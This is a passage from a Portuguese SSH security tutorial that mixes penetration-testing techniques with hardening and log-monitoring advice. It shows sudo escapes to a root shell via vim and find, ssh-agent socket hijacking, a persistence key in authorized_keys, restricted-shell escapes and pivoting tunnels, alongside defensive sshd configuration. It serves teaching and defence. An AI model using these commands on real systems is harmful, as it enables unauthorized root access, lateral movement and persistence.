d2VpZ2h0PSI0MDAiIGZpbGw9IiNmZmZmZmYiPkVzc2UgcHJvZ3JhbWEgYWJyZSB1bSBzaGVsbDwvdGV4dD4KPC9zdmc+Cg==)

Assim que entrar, pergunte ao sudo o que você pode executar:

```bash
sudo -l

# Se o vim for permitido sem senha
sudo vim -c ':!/bin/bash'

# Se o find for permitido sem senha
sudo find /etc/passwd -exec /bin/bash \;
```

Tanto `vim` quanto `find` podem executar outros programas. Se o sudo os executa como root, o shell que eles abrem também é de root: `id` deve responder `uid=0(root)`.

### Chaves fracas e certificados

Um erro do OpenSSL no Debian (CVE-2008-0166) gerava chaves previsíveis: são poucas e estão reunidas em arquivos públicos. Se num `authorized_keys` antigo você encontrar uma, dá para baixar a privada correspondente já pronta. Isso atinge sistemas muito antigos e equipamentos que nunca foram atualizados.

Algumas empresas usam **certificados SSH**: uma chave assinada por uma autoridade interna, válida para certos usuários. Se encontrar um, veja para quem ele vale:

```bash
ssh-keygen -L -f user_key-cert.pub
ssh -o CertificateFile=user_key-cert.pub -i user_key user@server
```

A linha `Principals` lista os usuários com os quais você pode entrar, e `Valid` mostra a validade. Quem rouba a chave da autoridade pode emitir um certificado para qualquer pessoa.

## As vulnerabilidades de SSH para verificar

As falhas que permitem entrar sem credenciais são raras. Reconheça-as pela versão e pelo programa, porque “SSH” não é só OpenSSH:

| Falha | Quem é afetado | O que permite |
| --- | --- | --- |
| CVE-2024-6387 (regreSSHion) | OpenSSH de 8.5p1 a 9.7p1, exceto no OpenBSD | Execução de código como root sem login; depende de timing e exige muitas tentativas |
| CVE-2024-3094 (xz) | xz 5.6.0 e 5.6.1, nos pacotes publicados | Um backdoor inserido na biblioteca `liblzma` |
| CVE-2025-32433 | Servidor SSH do Erlang/OTP antes de `27.3.3`, `26.2.5.11` e `25.3.2.20` | Comandos sem credenciais |
| CVE-2018-10933 | `libssh` antes de 0.7.6 e 0.8.4 | Acesso sem autenticar |
| CVE-2023-48795 (Terrapin) | OpenSSH antes de 9.6 e outros | Quem está no meio remove mensagens no início; impacto prático baixo |
| CVE-2023-38408 | `ssh-agent` antes de 9.3p2 | Código na máquina de quem encaminha o agente a um servidor hostil |

`libssh` e o Erlang não são OpenSSH: você os reconhece pelo banner. Em um teste real, o regreSSHion é identificado pela versão do pacote; testá-lo num servidor em produção ocupa as conexões e pode deixar os administradores de fora.

## Túnel SSH (SSH tunnel) e port forwarding: alcançar serviços internos

Uma sessão SSH pode transportar outro tráfego: é o **port forwarding**, o encaminhamento de porta. Para quem administra é cômodo; para quem ataca é pivoting (usar uma máquina comprometida para chegar às outras).

| Opção | Onde a porta é aberta | Quando serve |
| --- | --- | --- |
| `-L` | No seu PC | Um serviço específico que só o servidor enxerga |
| `-R` | No servidor | Fazer quem chega ao servidor alcançar o seu PC |
| `-D` | No seu PC, como proxy SOCKS | A rede interna inteira |
| `-J` | Em lugar nenhum | Passar por um servidor ponte para chegar a outro |

```bash
# Local: o painel web na porta 8080 do servidor abre no seu PC
ssh -N -L 8080:localhost:8080 user@server

# Remoto: a porta 9000 do servidor chega à 22 do seu PC
ssh -N -R 9000:localhost:22 user@server

# Dinâmico: proxy SOCKS na porta 1080
ssh -N -D 1080 user@server
proxychains nmap -sT -Pn <INTERNAL_IP>

# Salto: pelo primeiro servidor até o segundo
ssh -J user@bastion user@internal
```

`-N` não abre o terminal, `-f` manda tudo para segundo plano. Com `-L`, `localhost` é visto pelo servidor, não por você: é o erro mais comum. Pelo proxy SOCKS passam só conexões TCP completas, então com o Nmap são necessários `-sT` e `-Pn`, e a varredura é lenta. A porta aberta com `-R` só é acessível a partir do próprio servidor, a menos que quem o administra tenha ativado `GatewayPorts`.

Existe também uma VPN de verdade com `-w`, mas é preciso `PermitTunnel` no servidor, que por padrão vem desligado.

### SSHFS: abrir uma pasta remota como se fosse sua

O **SSHFS** liga uma pasta do servidor a uma pasta do seu computador, passando pelo SSH. No servidor você não instala nada: basta que ele aceite SFTP.

```bash
sudo apt install sshfs
mkdir -p ~/mnt

sshfs user@server:/remote/dir ~/mnt

# Quando terminar
fusermount3 -u ~/mnt
```

Em um teste autorizado é prático para procurar senhas e chaves com as ferramentas do seu PC. Se você defende, lembre que um usuário limitado a SFTP ainda pode ler tudo o que as permissões deixam ver.

### Um usuário “só SFTP” pode abrir túneis

Muitos servidores dão aos clientes um usuário que só transfere arquivos, com `ForceCommand internal-sftp`. No nosso laboratório um comando normal é recusado:

```text
This service allows sftp connections only.
```

Ainda assim, com o mesmo usuário `ssh -N -L 9000:localhost:8080 user@server` abriu o painel interno. `ForceCommand` bloqueia comandos, não túneis. Quando num teste você encontrar credenciais “inúteis” porque só servem para SFTP, experimente isto antes de descartá-las.

### Sair de um shell limitado

Às vezes você entra e pode usar só alguns comandos, porque o usuário tem um shell restrito. Peça outro no momento da conexão:

```bash
ssh user@server -t /bin/sh
ssh user@server -t "bash --noprofile"
```

A segunda evita os arquivos de inicialização, onde costuma estar a trava. Não funciona se o limite for imposto pelo servidor com `ForceCommand`.

## Roubar a sessão: agente, chaves adicionadas e Kerberos

O agente SSH mantém na memória as chaves já abertas. Com `ssh -A` um administrador o leva consigo para o servidor, para pular para o próximo. Quem é root nesse servidor pode usá-lo enquanto a sessão durar, sem nunca ver a chave:

```bash
# Como root no servidor comprometido
ls -l /tmp/ssh-*/agent.*
SSH_AUTH_SOCK=/tmp/ssh-XXXX/agent.1234 ssh-add -l
SSH_AUTH_SOCK=/tmp/ssh-XXXX/agent.1234 ssh user@server
```

`ssh-add -l` lista as chaves carregadas. A última linha entra em outra máquina com a identidade do administrador. As versões novas podem colocar o arquivo do agente em `~/.ssh/agent`. Se o administrador usar `-J` em vez de `-A`, no servidor do meio não sobra nada para roubar.

Para voltar depois, basta uma linha a mais em `~/.ssh/authorized_keys`: a sua chave pública. Trocar a senha do usuário não a remove. Num teste, isso só se faz se estiver previsto nos acordos; anote e remova no final.

Nas redes Windows com máquinas Linux no domínio, o SSH pode aceitar Kerberos (o sistema de tickets do Active Directory). Com um ticket válido a senha deixa de ser necessária:

```bash
kinit <user>
ssh -o GSSAPIAuthentication=yes <user>@<host.fqdn>
```

É preciso o nome completo da máquina, não o endereço IP, e o relógio sincronizado com o controlador de domínio.

## Como defender o SSH: configuração, verificações e logs

A medida mais eficaz é desligar o acesso por senha, que elimina brute force, spraying e credenciais de fábrica de uma vez. Antes, teste entrar com a chave e mantenha a sessão atual aberta enquanto faz isso. Depois, num arquivo dentro de `/etc/ssh/sshd_config.d/`:

```text
PermitRootLogin no
PubkeyAuthentication yes
PasswordAuthentication no
KbdInteractiveAuthentication no
AllowUsers admin deploy
MaxAuthTries 3
LogLevel VERBOSE
```

Substitua `admin deploy` pelos seus usuários: quem não estiver na lista fica de fora. Se usar um segundo fator com código, deixe `KbdInteractiveAuthentication` ligado e peça ambos com `AuthenticationMethods publickey,keyboard-interactive`.

> **A armadilha do Ubuntu.** Para a maioria das opções o OpenSSH usa o **primeiro** valor que lê, e os arquivos em `sshd_config.d` são lidos antes de `sshd_config`. Se lá dentro estiver `PasswordAuthentication yes` (em muitos servidores de nuvem quem coloca é `50-cloud-init.conf`), o seu `no` no arquivo principal não conta. No nosso laboratório foi assim.

Por isso, não confie no arquivo: pergunte ao servidor o que ele está realmente usando.

```bash
sudo sshd -t
sudo sshd -T | grep -i passwordauthentication
sudo systemctl restart ssh.service
```

Se a segunda linha responder `passwordauthentication yes`, procure o arquivo que vem antes.

### Fechar túneis e chaves poderosas demais

- **Usuários SFTP**: adicione `DisableForwarding yes` ao lado de `ForceCommand internal-sftp`, assim os túneis também desaparecem.
- **Chaves dos scripts**: antes da chave, em `authorized_keys`, escreva `restrict` e o comando permitido, por exemplo `command="/usr/local/bin/backup.sh",restrict`. Quem roubar a chave só consegue executar isso: no laboratório, até o túnel foi recusado.
- **Agente**: use `-J` em vez de `-A` e coloque `AllowAgentForwarding no` onde não for necessário.
- **Túneis para todos os outros**: `AllowTcpForwarding no` ajuda pouco se o usuário tiver um shell, porque ele pode trazer um programa próprio.

### O que observar nos logs

No Ubuntu as mensagens vão para o log do sistema:

```bash
sudo journalctl -fu ssh.service
```

```text
Failed password for lab from 127.0.0.1 port 54758 ssh2
Accepted password for lab from 127.0.0.1 port 54774 ssh2
Accepted publickey for lab from 127.0.0.1 port 38164 ssh2: ED25519 SHA256:kT0WRqwAiV/Uasw+RD3ADV2NlVl9kRPIRwsqbMU7+mg
```

- **Muitas `Failed password` e depois uma `Accepted`** do mesmo endereço: pode ser um brute force bem-sucedido, ou um usuário que digitou errado. Veja endereço, horário e quantidade, e, enquanto não descartar a primeira hipótese, trate a conta como comprometida.
- **`Accepted publickey` com uma impressão digital que você não conhece**: compare com `ssh-keygen -l -f` nas chaves autorizadas. Uma a mais é uma porta deixada aberta.
- **Um endereço só contra muitos usuários**: é spraying, e os bloqueios por conta individual não o detêm.

O fail2ban lê essas mensagens e bloqueia quem insiste. É útil em servidores que precisam aceitar senhas ou que têm um OpenSSH sem PerSourcePenalties. Mudar o SSH para outra porta reduz o barulho dos bots, mas uma varredura completa o encontra de novo: considere isso uma forma de arrumar a casa, não uma defesa. Melhor ainda é deixar a 22 acessível só pela VPN ou por endereços conhecidos.

## Perguntas frequentes sobre SSH

### Qual é a porta padrão do SSH?

A 22, em TCP. A 2222 é a escolha mais comum quando ela é mudada: usa-se `ssh -p 2222 user@server`. Se uma porta diferente responder com `SSH-2.0`, ali também é SSH.

### Qual é um bom programa para SSH no Windows?

O que já vem instalado: abra o PowerShell e digite `ssh`. O PuTTY e o Bitvise servem se você preferir janelas ou quiser salvar conexões com um clique. O PuTTY usa um formato próprio de chaves, com extensão `.ppk`.

### Como copio um arquivo com SSH?

Com `scp`: primeiro o arquivo, depois o destino, como em `scp report.txt user@TARGET_IP:/tmp/`. Para uma pasta acrescente `-r`. O SFTP faz o mesmo trabalho de forma interativa e usa a mesma porta e as mesmas credenciais.

### Dá para usar SSH pelo celular?

Sim, com um aplicativo que funcione como cliente. No Android há o Termux: você instala o pacote `openssh` e escreve `ssh user@server`, como no computador. No iPhone e no iPad é preciso um aplicativo com cliente SSH. O contrário, isto é, entrar em um iPhone com SSH, não é previsto pela Apple: só funciona em aparelhos com jailbreak (as proteções do iOS removidas).

### Por que recebo “Permission denied (publickey)”?

O servidor só aceita chaves e nenhuma das suas serve. Confira o nome de usuário, a chave indicada com `-i` e as permissões de `authorized_keys`. Com `ssh -v user@server` você vê quais chaves o cliente está tentando.

### Por que recebo “Connection refused”?

O servidor é alcançável, mas nessa porta não responde ninguém: o SSH está desligado, escuta em outra porta ou um firewall recusa. No servidor confira com `sudo systemctl status ssh.service`, depois tente de novo com a porta certa e `-p`. Se, em vez disso, o comando fica parado e depois expira, geralmente um firewall descarta os pacotes ou o endereço está errado.

### O SSH é seguro mesmo com a porta 22 exposta na Internet?

O risco cai muito se aceitar só chaves, estiver atualizado e o root não puder entrar. Mesmo assim, um serviço exposto continua sendo alvo. Se puder, deixe-o acessível só por VPN. Com senhas ativas ele receberá tentativas automáticas o tempo todo, e basta uma conta fraca para perder o servidor.

## Fontes

- [OpenSSH: Security](https://www.openssh.com/security.html)
- [OpenSSH server - Ubuntu Server documentation](https://documentation.ubuntu.com/server/how-to/security/openssh-server/)
- [Get started with OpenSSH Server for Windows - Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/administration/openssh/openssh_install_firstuse)
